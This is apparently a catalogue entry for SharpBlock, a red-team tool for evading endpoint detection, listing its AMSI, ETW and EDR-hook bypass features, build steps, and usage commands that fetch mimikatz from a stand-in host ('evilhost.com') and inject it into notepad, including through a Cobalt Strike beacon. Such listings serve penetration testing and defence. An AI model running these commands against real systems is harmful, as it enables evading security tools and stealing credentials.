---
name: "SharpBlock"
url: "https://github.com/CCob/SharpBlock"
tagline: "EDR bypass via entry point execution prevention"
order: 3
added: 2023-01-06
---

A method of bypassing EDR's active projection DLL's by preventing entry point execution.

**Features:**

- Blocks EDR DLL entry point execution, which prevents EDR hooks from being placed.
- Patchless AMSI bypass that is undetectable from scanners looking for Amsi.dll code patches at runtime.
- Host process that is replaced with an implant PE that can be loaded from disk, HTTP or named pipe (Cobalt Strike).
- Implanted process is hidden to help evade scanners looking for hollowed processes.
- Command line args are spoofed and implanted after process creation using stealthy EDR detection method.
- Patchless ETW bypass.
- Blocks NtProtectVirtualMemory invocation when callee is within the range of a blocked DLL's address space.

**Install:** 

Use [Visual Studio 2019 Community Edition](https://visualstudio.microsoft.com/vs/community/) to compile the SharpBlock binary.

Open the SharpBlock [project .sln](https://github.com/CCob/SharpBlock), choose "Release", and build.

**Usage:** 

```bash
# Launch mimikatz over HTTP using notepad as the host process, blocking SylantStrike's DLL
SharpBlock -e http://evilhost.com/mimikatz.bin -s c:\windows\system32\notepad.exe -d "Active Protection DLL for SylantStrike" -a coffee

# Launch mimikatz using Cobalt Strike beacon over named pipe using notepad as the host process, blocking SylantStrike's DLL
execute-assembly SharpBlock.exe -e \\.\pipe\mimi -s c:\windows\system32\notepad.exe -d "Active Protection DLL for SylantStrike" -a coffee
upload_file /home/haxor/mimikatz.exe \\.\pipe\mimi
```

Nice PenTestPartners blog post [here](https://www.pentestpartners.com/security-blog/patchless-amsi-bypass-using-sharpblock/).

![image](https://user-images.githubusercontent.com/100603074/210983524-d6ea4255-7c47-45bb-8b13-9f6240735b0e.png)

*Image used from https://youtu.be/0W9wkamknfM*
